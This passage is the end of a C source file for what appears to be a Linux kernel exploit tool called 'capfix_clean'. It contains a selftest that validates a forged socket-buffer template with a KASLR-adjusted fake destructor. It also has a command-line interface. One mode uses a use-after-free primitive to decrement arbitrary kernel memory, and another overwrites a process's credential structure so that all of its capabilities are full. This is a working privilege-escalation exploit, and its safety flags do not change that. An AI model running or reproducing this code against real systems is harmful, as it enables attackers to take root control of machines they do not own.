            ok = ok && rd64(t + FAKE_OFF_2 + SKB_SK_OFF) ==
                           t2 - SOCK_SK_RMEM_ALLOC_OFF &&
                 rd64(t + FAKE_OFF_2 + SKB_DESTRUCTOR_OFF) ==
                           LINK_SOCK_RMEM_FREE_CFI + slide &&
                 t[FAKE_OFF_2 + SKB_FLAGS_OFF] == 0x08 &&
                 rd32(t + FAKE_OFF_2 + SKB_TRUESIZE_OFF) == d2 &&
                 rd32(t + FAKE_OFF_2 + SKB_USERS_OFF) == 1 &&
                 rd32(t + FAKE_OFF_2 + FCLONE_REF_REL) == 2;
            /* no candidate pointer write may touch either fake block */
            ok = ok && template_layout_ok();
            free(t);
        }
        /* single-word variant: no rxpmtu pointer, no second fake */
        t = (uint8_t *)malloc(TEMPLATE_LEN);
        if (ok && t) {
            build_template(t, TEMPLATE_LEN, base, t1, d1, 0, 0, slide);
            ok = rd64(t + 0x9a0) == base + FAKE_OFF_1 &&
                 rd64(t + 0x9a8) == 0 &&
                 rd32(t + FAKE_OFF_2 + SKB_TRUESIZE_OFF) == 0 &&
                 rd32(t + FAKE_OFF_2 + FCLONE_REF_REL) == 0;
            free(t);
        } else if (t) {
            free(t);
        }
        ST_CASE("template-layout", ok);
    }

    logmsg("selftest: %d/%d checks PASS", checks - failures, checks);
    if (failures == 0)
        logmsg("selftest: PASS");
    else
        logmsg("selftest: FAIL");
    if (failures != 0)
        logmsg("selftest: %d check(s) FAILED", failures);
#undef ST_CASE
    return failures == 0 ? 0 : 1;
}

/* ------------------------------------------------------------------------- */
/* CLI                                                                       */
/* ------------------------------------------------------------------------- */

static void usage(void)
{
    fprintf(stderr,
            "usage:\n"
            "  capfix_clean --capfix <cred_hex> <target_pid> <slide_hex>\n"
            "  capfix_clean --decrement <target_hex> <delta> [<slide_hex>] "
            "[<target2_hex> <delta2>] [--slide <slide_hex>]\n"
            "  capfix_clean --selftest\n"
            "  capfix_clean --check        (environment/perf preflight only, no writes)\n"
            "\n"
            "Environment:\n"
            "  CAPFIX_ALLOW_UNVERIFIED=1  permit the 16 KiB unverified trigger "
            "fallback when the kmalloc tracepoint is unavailable or --decrement "
            "is used without it\n"
            "  CAPFIX_NO_UNVERIFIED=1     forbid the unverified fallback\n"
            "  CAPFIX_SKIP_UID_GUARD=1    do not require the target's real UID "
            "to be 0\n"
            "  CAPFIX_ALLOW_SLIDE_ZERO=1  permit slide 0 (link-time destructor; "
            "only if KASLR is disabled)\n"
            "Exit codes: 0 success, 1 primitive failure, 2 usage error, "
            "4 target unreadable/ineligible, 5 capabilities not full.\n");
}

static int do_decrement(const struct dec_args *da)
{
    struct uar_env env;
    int rc;

    if (da->slide == 0 && !env_flag("CAPFIX_ALLOW_SLIDE_ZERO")) {
        logmsg("decrement: refusing to arm with slide=0: the fake destructor "
               "would be the link-time address, which is only valid if KASLR is "
               "off. Pass the real slide (3rd positional or --slide), or set "
               "CAPFIX_ALLOW_SLIDE_ZERO=1 if KASLR truly is disabled.");
        return 1;
    }
    if (da->slide == 0)
        logmsg("decrement: slide=0 -> destructor uses link-time address "
               "(CAPFIX_ALLOW_SLIDE_ZERO=1)");
    else if (da->slide_warn)
        logmsg("decrement: WARNING: slide %016" PRIx64 " is outside the usual "
               "[0x1000000000,0x3000000000) range", da->slide);

    if (setup_uar(da->slide, 0, 0, &env) != 0) {
        logmsg("decrement: preflight failed; no kernel write attempted");
        return 1;
    }
    if (env.kmalloc_id < 0 && !env.allow_unverified) {
        logmsg("decrement: no verified kmalloc capture available; refusing to "
               "close a stale child unverified (set CAPFIX_ALLOW_UNVERIFIED=1 "
               "to allow the 16 KiB fallback)");
        close(env.l4fd);
        return 1;
    }
    rc = run_attempt(&env, da->t1, da->d1, da->t2, da->d2, 0);
    if (env.l4fd >= 0)
        close(env.l4fd);
    if (rc != 0) {
        logmsg("decrement: FAILED (target not confirmed modified); t1=%016" PRIx64
               " d1=0x%08x", da->t1, da->d1);
        return 1;
    }
    logmsg("decrement: completed: [%016" PRIx64 "] -= 0x%08x (mod 2^32)%s",
           da->t1, da->d1, da->t2 ? " (+second word)" : "");
    if (da->t2)
        logmsg("decrement:             [%016" PRIx64 "] -= 0x%08x (mod 2^32)",
               da->t2, da->d2);
    logmsg("decrement: the helper does not read back the target; verify it "
           "externally");
    return 0;
}

static int do_capfix(const struct capfix_args *ca)
{
    struct cap_snapshot snap;
    struct uar_env env;
    struct real_cap_ctx rctx;
    struct capfix_ops ops;
    int code = 0, rc, guard;

    /* Read the target before any kernel write. */
    if (read_status_caps(ca->pid, &snap) != 0) {
        logmsg("target: /proc/%d/status is unreadable; failing before any "
               "kernel write", ca->pid);
        return 4;
    }
    logmsg("target: pid=%d uid=%lu CapInh=%016" PRIx64 " CapPrm=%016" PRIx64
           " CapEff=%016" PRIx64 " CapBnd=%016" PRIx64 " CapAmb=%016" PRIx64,
           ca->pid, snap.uid, snap.cap[0], snap.cap[1], snap.cap[2],
           snap.cap[3], snap.cap[4]);
    guard = !env_flag("CAPFIX_SKIP_UID_GUARD");
    if (guard && snap.have_uid && snap.uid != 0) {
        logmsg("target: real uid is %lu, expected 0; refusing to modify "
               "capabilities (set CAPFIX_SKIP_UID_GUARD=1 to override)",
               snap.uid);
        return 4;
    }
    logmsg("capfix: cred=%016" PRIx64 " pid=%d slide=%016" PRIx64
           " want=%016" PRIx64, ca->cred, ca->pid, ca->slide,
           (uint64_t)CAP_FULL);
    if (ca->slide == 0 && !env_flag("CAPFIX_ALLOW_SLIDE_ZERO")) {
        logmsg("capfix: refusing to arm with slide=0: the fake destructor would "
               "be the link-time address, which is only valid if KASLR is off. "
               "Pass the real slide, or set CAPFIX_ALLOW_SLIDE_ZERO=1 if KASLR "
               "truly is disabled.");
        return 1;
    }
    if (ca->slide == 0)
        logmsg("capfix: slide=0 -> destructor uses link-time address "
               "(CAPFIX_ALLOW_SLIDE_ZERO=1)");

    if (setup_uar(ca->slide, 1, 0, &env) != 0) {
        logmsg("capfix: environment/perf preflight failed; no kernel write "
               "attempted");
        return 1;
    }
    if (env.kmalloc_id < 0 && !env.allow_unverified) {
        logmsg("capfix: no verified kmalloc capture available and unverified "
               "fallback is disabled; aborting before any write");
        close(env.l4fd);
        return 1;
    }

    memset(&rctx, 0, sizeof(rctx));
    rctx.pid = ca->pid;
    rctx.env = &env;
    memset(&ops, 0, sizeof(ops));
    ops.read = real_cap_read;
    ops.write = real_cap_write;
    ops.sleep_ms = real_cap_sleep;
    ops.ctx = &rctx;
    ops.cred = ca->cred;
    ops.check_uid = guard;
    ops.log = 1;
    ops.write_count = NULL;

    rc = apply_capfix(&ops, &code);
    if (env.l4fd >= 0)
        close(env.l4fd);
    if (rc != 0) {
        logmsg("capfix: FAILED (exit=%d); capabilities are NOT confirmed full",
               code);
        return code ? code : 5;
    }
    logmsg("capfix: SUCCESS: all five capability fields are %016" PRIx64,
           (uint64_t)CAP_FULL);
    return 0;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);

    if (argc < 2) {
        usage();
        return 2;
    }
    if (strcmp(argv[1], "--selftest") == 0) {
        if (argc != 2) {
            fprintf(stderr, "capfix: --selftest takes no arguments\n");
            return 2;
        }
        return selftest();
    }
    if (strcmp(argv[1], "--capfix") == 0) {
        struct capfix_args ca;
        char err[256];

        memset(&ca, 0, sizeof(ca));
        err[0] = '\0';
        if (parse_capfix_args(argc - 2, argv + 2, &ca, err, sizeof(err)) != 0) {
            logmsg("usage: %s", err[0] ? err : "invalid --capfix arguments");
            usage();
            return 2;
        }
        return do_capfix(&ca);
    }
    if (strcmp(argv[1], "--decrement") == 0) {
        struct dec_args da;
        char err[256];

        memset(&da, 0, sizeof(da));
        err[0] = '\0';
        if (parse_decrement_args(argc - 2, argv + 2, &da, err, sizeof(err)) != 0) {
            logmsg("usage: %s", err[0] ? err : "invalid --decrement arguments");
            usage();
            return 2;
        }
        return do_decrement(&da);
    }
    if (strcmp(argv[1], "--check") == 0) {
        struct uar_env env;

        if (argc != 2) {
            fprintf(stderr, "capfix: --check takes no arguments\n");
            return 2;
        }
        if (setup_uar(0, 1, 1, &env) != 0) {
            logmsg("check: FAILED (perf/rlimit/CPU/listener preflight)");
            return 1;
        }
        logmsg("check: OK: perf tracepoints usable (kmem_cache_alloc=%d "
               "kmalloc=%s%d), allow_unverified=%d, RLIMIT_NOFILE ok",
               env.kmem_id, env.kmalloc_id < 0 ? "unavailable/" : "",
               env.kmalloc_id, env.allow_unverified);
        if (env.l4fd >= 0)
            close(env.l4fd);
        return 0;
    }
    if (strcmp(argv[1], "--help") == 0 || strcmp(argv[1], "-h") == 0) {
        usage();
        return 0;
    }
    logmsg("unknown mode '%s'", argv[1]);
    usage();
    return 2;
}
